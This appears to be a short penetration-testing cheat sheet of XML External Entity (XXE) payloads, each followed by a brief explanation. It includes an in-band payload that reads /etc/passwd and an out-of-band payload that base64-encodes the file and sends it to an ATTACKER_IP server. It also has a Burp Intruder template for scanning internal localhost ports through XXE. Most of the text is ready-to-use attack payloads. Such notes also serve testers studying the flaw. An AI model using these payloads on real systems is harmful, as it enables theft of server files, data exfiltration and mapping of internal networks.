## In-Band XXE
```
<!DOCTYPE foo [
<!ELEMENT foo ANY >
<!ENTITY xxe SYSTEM "file:///etc/passwd" >]>

```
### What it does:
Defines an external entity that reads the local file /etc/passwd.
When &xxe; is referenced in the XML body, the file contents are returned directly in the server’s response (in-band).

## Out-of-Band (OOB) XXE
```
<!ENTITY % cmd SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">
<!ENTITY % oobxxe "<!ENTITY exfil SYSTEM 'http://ATTACKER_IP:1337/?data=%cmd;'>">
%oobxxe;

```
### What it does:
Reads /etc/passwd, base64‑encodes it, and forces the XML parser to make an outgoing HTTP request to the attacker server containing the file contents.
Used when no response is reflected (blind XXE).

## Internal Network Scanning (Burp Intruder + In-Band XXE)
```
<!DOCTYPE foo [
  <!ELEMENT foo ANY >
  <!ENTITY xxe SYSTEM "http://localhost:§10§/" >
]>
<contact>
  <name>&xxe;</name>
  <email>test@test.com</email>
  <message>test</message>
</contact>

```
### What it does:
Forces the XML parser to make an HTTP request to internal services by resolving the external entity.
The §10§ marker is used with Burp Intruder to iterate over ports or paths on localhost.
By observing response content, status codes, or timing differences, internal services can be discovered and mapped from within the target’s network.
